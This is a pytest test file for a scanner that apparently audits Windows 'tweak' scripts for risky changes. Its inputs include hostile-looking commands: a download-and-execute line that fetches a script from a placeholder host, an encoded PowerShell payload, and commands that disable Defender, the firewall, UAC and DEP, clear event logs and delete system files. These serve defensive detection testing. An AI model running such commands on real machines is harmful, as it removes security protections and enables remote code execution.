from pathlib import Path

import pytest

from tweakaudit import scan

FIXTURES = Path(__file__).parent / "fixtures"


def rules(text, shell):
    return [finding.rule for _, finding in scan.scan_script(text, shell)[1]]


def test_powershell_fixture():
    report = scan.scan_file(FIXTURES / "sample-tweaks.ps1")
    assert report.error is None
    found = {(f.line, f.rule) for f in report.findings}
    assert {
        (8, "gpu-scheduling"),
        (9, "defender-realtime-off"),
        (11, "defender-realtime-off"),
        (11, "defender-exclusion"),
        (12, "apps-removed"),
        (13, "apps-all-removed"),
        (14, "service-off"),
        (15, "security-service-off"),
        (16, "task-off"),
        (17, "boot-timer"),
        (18, "hypervisor-off"),
        (19, "remote-code"),
        (20, "key-removed"),
        (21, "unresolved-path"),
        (22, "hibernate-off"),
    } == found


def test_batch_fixture():
    report = scan.scan_file(FIXTURES / "sample-tweaks.bat")
    found = {(f.line, f.rule) for f in report.findings}
    assert {
        (4, "uac-off"),
        (5, "autostart"),
        (6, "service-off"),
        (6, "service-stopped"),
        (7, "security-service-off"),
        (8, "firewall-off"),
        (9, "restore-points-deleted"),
        (10, "task-off"),
        (11, "dep-off"),
        (12, "trim-off"),
        (13, "defender-cloud-off"),
        (14, "policy-key-removed"),
    } == found


def test_reg_fixture():
    report = scan.scan_file(FIXTURES / "sample-tweaks.reg")
    assert report.kind == "reg"
    assert {f.rule for f in report.findings} >= {
        "defender-realtime-off",
        "cpu-mitigations-off",
        "service-removed",
    }
    assert all(f.undo for f in report.findings)


def test_comments_are_ignored():
    text = "# reg add HKLM\\X /v A /d 1\n<#\nbcdedit /set nx AlwaysOff\n#>\nWrite-Host 'reg add' # bcdedit /delete\n"
    assert rules(text, "ps") == []
    assert (
        rules("rem bcdedit /set nx AlwaysOff\n:: netsh advfirewall set allprofiles state off\n", "cmd") == []
    )


def test_line_continuations_keep_the_first_line_number():
    text = "Write-Host hi\nSet-ItemProperty -Path HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\System `\n  -Name EnableSmartScreen -Value 0\n"
    assert scan.scan_script(text, "ps")[1][0][0] == 2
    batch = "echo\nreg add HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\System ^\n /v EnableSmartScreen /t REG_DWORD /d 0 /f\n"
    assert [(line, f.rule) for line, f in scan.scan_script(batch, "cmd")[1]] == [(2, "smartscreen-off")]


def test_variables_are_expanded():
    text = '$k = "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender"\nSet-ItemProperty "$k" DisableAntiSpyware 1\n'
    assert rules(text, "ps") == ["defender-off"]
    assert rules('set "T=%windir%\\System32"\ndel /f /q "%T%\\drivers\\x.sys"\n', "cmd") == [
        "system-files-deleted"
    ]


def test_wrapped_commands_are_scanned():
    assert rules(
        'cmd /c "reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\WinDefend /v Start /t REG_DWORD /d 4 /f"',
        "ps",
    ) == ["security-service-off"]
    assert rules('powershell.exe -NoProfile -Command "Set-NetFirewallProfile -Enabled False"', "cmd") == [
        "firewall-off"
    ]


def test_remote_code_and_downloads():
    assert rules("iex (New-Object Net.WebClient).DownloadString('https://x.invalid/a.ps1')", "ps") == [
        "remote-code"
    ]
    assert rules("Invoke-WebRequest https://x.invalid/a.zip -OutFile a.zip", "ps") == ["download"]
    assert rules("powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "cmd") == ["hidden-code"]


def test_sc_in_powershell_is_set_content():
    assert rules("sc C:\\temp\\file.txt 'start= disabled'", "ps") == []
    assert rules("sc.exe config WinDefend start= disabled", "ps") == ["security-service-off"]


def test_reg_exe_variants():
    assert rules("reg delete HKCU\\Software\\X /va /f", "cmd") == ["values-removed"]
    assert rules("reg delete HKCU\\Software\\X /v Y /f", "cmd") == ["value-removed"]
    assert rules("reg import tweaks.reg", "cmd") == ["reg-import"]
    assert rules("reg add HKCU\\Software\\X /f", "cmd") == []
    assert rules("reg query HKLM\\Software", "cmd") == []
    assert rules('reg add "%UNKNOWN%\\X" /v A /d 1 /f', "cmd") == ["unresolved-registry"]


def test_other_commands():
    assert rules("Set-ExecutionPolicy Unrestricted -Force", "ps") == ["execution-policy"]
    assert rules("Set-ExecutionPolicy Bypass -Scope Process", "ps") == []
    assert rules("Set-ProcessMitigation -System -Disable DEP,CFG", "ps") == ["exploit-protection-off"]
    assert rules("takeown /f C:\\Windows\\System32\\x.dll", "cmd") == ["system-files-ownership"]
    assert rules("wevtutil cl System", "cmd") == ["event-log-cleared"]
    assert rules("dism /online /cleanup-image /startcomponentcleanup /resetbase", "cmd") == [
        "updates-permanent"
    ]
    assert rules("bcdedit /deletevalue useplatformclock", "cmd") == ["boot-setting-reset"]
    assert rules("bcdedit /set nx OptIn", "cmd") == []
    assert (
        rules(
            "Get-AppxProvisionedPackage -Online | Where-Object DisplayName -like '*Xbox*' | Remove-AppxProvisionedPackage -Online",
            "ps",
        )[0]
        == "apps-deprovisioned"
    )
    assert rules("Get-AppxPackage *SecHealthUI* | Remove-AppxPackage", "ps") == ["security-app-removed"]
    assert rules(
        'Add-Content -Path "$env:windir\\System32\\drivers\\etc\\hosts" -Value "0.0.0.0 x"', "ps"
    ) == ["hosts-file"]
    assert rules("netsh int tcp set global autotuninglevel=disabled", "cmd") == ["network-tweak"]


def test_utf16_script_and_size_limit(tmp_path, monkeypatch):
    script = tmp_path / "x.ps1"
    script.write_bytes(b"\xff\xfe" + "bcdedit /set testsigning on\n".encode("utf-16-le"))
    assert [f.rule for f in scan.scan_file(script).findings] == ["test-signing-on"]
    monkeypatch.setattr(scan, "MAX_FILE_BYTES", 4)
    assert "larger than" in (scan.scan_file(script).error or "")


def test_bad_reg_file_is_an_error(tmp_path):
    bad = tmp_path / "bad.reg"
    bad.write_text("not a reg file")
    report = scan.scan_file(bad)
    assert report.error and "line 1" in report.error


def test_discover(tmp_path):
    (tmp_path / "a.reg").write_text("x")
    (tmp_path / "notes.txt").write_text("x")
    (tmp_path / ".git").mkdir()
    (tmp_path / ".git" / "hook.ps1").write_text("x")
    (tmp_path / "sub").mkdir()
    (tmp_path / "sub" / "b.CMD").write_text("x")
    assert [p.name for p in scan.discover([tmp_path])] == ["a.reg", "b.CMD"]


@pytest.mark.parametrize(
    ("text", "expected"), [('a \'b c\' "d`"e"', ["a", "b c", 'd"e']), ("x ''", ["x", ""])]
)
def test_split_args(text, expected):
    assert scan.split_args(text, "ps") == expected


def test_printed_text_is_not_a_command():
    assert (
        rules(
            "echo reg add HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\System /v EnableSmartScreen /d 0",
            "cmd",
        )
        == []
    )
    assert rules(
        "echo y| reg add HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\System /v EnableSmartScreen /t REG_DWORD /d 0 /f",
        "cmd",
    ) == ["smartscreen-off"]
